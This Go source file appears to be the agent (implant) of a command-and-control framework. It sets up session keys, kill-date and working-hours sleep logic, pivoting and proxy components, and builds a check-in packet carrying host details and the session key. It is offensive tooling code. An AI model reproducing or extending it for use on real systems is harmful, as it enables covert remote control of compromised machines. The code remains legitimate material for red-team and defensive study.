package main

import (
	"encoding/binary"
	"os"
	"path/filepath"
	"strconv"
	"time"
)

type agentInfo struct {
	AgentID      uint32
	ACP          uint16
	OEMCP        uint16
	GMTOffset    byte
	PID          uint16
	TID          uint16
	Arch64       bool
	Sys64        bool
	Elevated     bool
	IsServer     bool
	MajorVersion byte
	MinorVersion byte
	BuildNumber  uint32
	InternalIP   uint32
	ProcessName  string
	DomainName   string
	ComputerName string
	Username     string
}

type agent struct {
	info                 agentInfo
	config               *agentConfig
	commander            *commander
	jober                *jobController
	downloader           *downloader
	memorySaver          *memorySaver
	proxyfire            *proxyfire
	pivotter             *pivotter
	sessionKey           []byte
	pendingSessionKey    []byte
	hasPendingSessionKey bool
	active               bool
}

func newAgent(cfg *agentConfig) (*agent, error) {
	sessionKey, err := randomBytes(16)
	if err != nil {
		return nil, err
	}
	agentIDBytes, err := randomBytes(4)
	if err != nil {
		return nil, err
	}
	a := &agent{
		config:            cfg,
		jober:             newJobController(),
		downloader:        newDownloader(cfg.DownloadChunkSize),
		memorySaver:       newMemorySaver(),
		proxyfire:         newProxyfire(),
		pivotter:          newPivotter(),
		sessionKey:        sessionKey,
		pendingSessionKey: make([]byte, 16),
		active:            true,
	}
	a.info = collectAgentInfo(binary.LittleEndian.Uint32(agentIDBytes))
	a.commander = &commander{agent: a}
	return a, nil
}

func collectAgentInfo(agentID uint32) agentInfo {
	host, err := os.Hostname()
	if err != nil {
		host = ""
	}
	processName := filepath.Base(os.Args[0])
	if processName == "." || processName == string(filepath.Separator) {
		processName = ""
	}
	pid := uint16(os.Getpid())
	return agentInfo{
		AgentID:      agentID,
		ACP:          65001,
		OEMCP:        65001,
		GMTOffset:    gmtOffsetHours(),
		PID:          pid,
		TID:          pid,
		Arch64:       pointerSize64(),
		Sys64:        pointerSize64(),
		Elevated:     false,
		IsServer:     false,
		MajorVersion: 0,
		MinorVersion: 0,
		BuildNumber:  0,
		InternalIP:   0,
		ProcessName:  processName,
		DomainName:   "",
		ComputerName: host,
		Username:     "",
	}
}

func pointerSize64() bool {
	return strconv.IntSize == 64
}

func gmtOffsetHours() byte {
	_, offset := time.Now().Zone()
	return byte(int8(offset / 3600))
}

func (a *agent) isActive() bool {
	if !a.active {
		return false
	}
	if a.config.KillDate == 0 {
		return true
	}
	return uint32(time.Now().Unix()) < a.config.KillDate
}

func (a *agent) applyPendingSessionKey() {
	if !a.hasPendingSessionKey || len(a.pendingSessionKey) != 16 {
		return
	}
	copy(a.sessionKey, a.pendingSessionKey)
	for i := range a.pendingSessionKey {
		a.pendingSessionKey[i] = 0
	}
	a.hasPendingSessionKey = false
}

func (a *agent) workingSleepSeconds() uint32 {
	return workingSleepSecondsAt(a.config.WorkingTime, time.Now())
}

func workingSleepSecondsAt(workingTime uint32, now time.Time) uint32 {
	if workingTime == 0 {
		return 0
	}
	endM := int((workingTime >> 0) % 64)
	endH := int((workingTime >> 8) % 64)
	startM := int((workingTime >> 16) % 64)
	startH := int((workingTime >> 24) % 64)

	hour := now.Hour()
	minute := now.Minute()
	second := now.Second()

	var sleepMinutes int
	switch {
	case hour < startH:
		sleepMinutes = (startH-hour)*60 + (startM - minute)
	case endH < hour:
		sleepMinutes = (24-hour-1)*60 + (60 - minute)
		sleepMinutes += startH*60 + startM
	case hour == startH && minute < startM:
		sleepMinutes = startM - minute
	case hour == endH && endM <= minute:
		sleepMinutes = 23*60 + (60 + startM - minute)
	default:
		return 0
	}
	return uint32(sleepMinutes*60 - second)
}

func (a *agent) buildBeat() []byte {
	flag := byte(0)
	if a.info.IsServer {
		flag += 1
	}
	flag <<= 1
	if a.info.Elevated {
		flag += 1
	}
	flag <<= 1
	if a.info.Sys64 {
		flag += 1
	}
	flag <<= 1
	if a.info.Arch64 {
		flag += 1
	}

	p := newWirePacker()
	p.Pack32(a.config.AgentType)
	p.Pack32(a.info.AgentID)
	p.Pack32(a.config.SleepDelay)
	p.Pack32(a.config.JitterDelay)
	p.Pack32(a.config.KillDate)
	p.Pack32(a.config.WorkingTime)
	p.Pack16(a.info.ACP)
	p.Pack16(a.info.OEMCP)
	p.Pack8(a.info.GMTOffset)
	p.Pack16(a.info.PID)
	p.Pack16(a.info.TID)
	p.Pack32(a.info.BuildNumber)
	p.Pack8(a.info.MajorVersion)
	p.Pack8(a.info.MinorVersion)
	p.Pack32(a.info.InternalIP)
	p.Pack8(flag)
	p.PackBytes(a.sessionKey)
	p.PackString(a.info.DomainName)
	p.PackString(a.info.ComputerName)
	p.PackString(a.info.Username)
	p.PackString(a.info.ProcessName)

	if a.config.Transport != transportTCP {
		return append([]byte(nil), p.Bytes()...)
	}
	out := make([]byte, 4+len(p.Bytes()))
	binary.LittleEndian.PutUint32(out[:4], a.config.ListenerType)
	copy(out[4:], p.Bytes())
	return out
}
